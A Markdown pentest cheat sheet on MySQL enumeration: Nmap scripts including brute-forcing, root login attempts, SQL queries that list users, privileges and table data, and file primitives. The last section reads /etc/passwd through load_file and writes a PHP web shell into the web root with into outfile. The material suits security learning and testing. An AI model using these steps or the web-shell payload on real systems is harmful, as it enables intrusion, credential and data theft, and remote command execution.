---
title: 'MySQL Enumeration'
description: 'Manual connection, information gathering, data extraction, and file read/write primitives'
category: 'Network'
pubDate: '2026-12-29'
---

## Default Config File

```bash
/etc/mysql/mysql.conf.d/mysqld.cnf
```

## Dangerous Settings

```bash
user                  # MySQL service user (plaintext)
password              # MySQL password (plaintext)
admin_address         # IP for admin interface
debug                 # Verbose debugging output
sql_warnings          # Shows warnings (info disclosure)
secure_file_priv      # Controls data import/export
```

## Nmap

```bash
sudo nmap <IP> -sV -sC -p3306 --script mysql*
```

NSE scripts to check for:

```text
mysql-empty-password - Empty password accounts
mysql-brute - Brute force credentials
mysql-enum - Enumerate users
mysql-info - Version, capabilities, auth plugin
mysql-databases - List databases
mysql-users - Enumerate users
mysql-variables - Server variables
mysql-vuln-cve2012-2122 - Known vulnerabilities
```

## Manual Connection

```bash
# Test connection
mysql -u root -h <IP>

# With password
mysql -u root -pP4SSw0rd -h <IP>
```

## Information Gathering

```sql
-- Version info
select version();

-- Current user
select user();

-- List databases
show databases;

-- Use system database
use sys;
show tables;

-- Check connected hosts
select host, unique_users from host_summary;

-- Enumerate users
select user, host from mysql.user;

-- Check privileges
select user, Select_priv, Insert_priv, Update_priv, Delete_priv, Create_priv, Drop_priv, Super_priv from mysql.user;
```

## Data Extraction

```sql
-- Explore tables
use <database>;
show tables;

-- Dump table structure
describe <table>;
show columns from <table>;

-- Extract data
select * from <table>;

-- Search for specific data
select * from <table> where <column> = "value";
select * from <table> where name like '%Otto%';

-- Search all tables for a column name (information_schema)
select table_name from information_schema.columns where column_name = 'email';
select schema_name from information_schema.schemata;
```

## File Operations (if privileges allow)

```sql
-- Read files
select load_file('/etc/passwd');

-- Write files
select "<?php system($_GET['cmd']); ?>" into outfile '/var/www/html/shell.php';
```
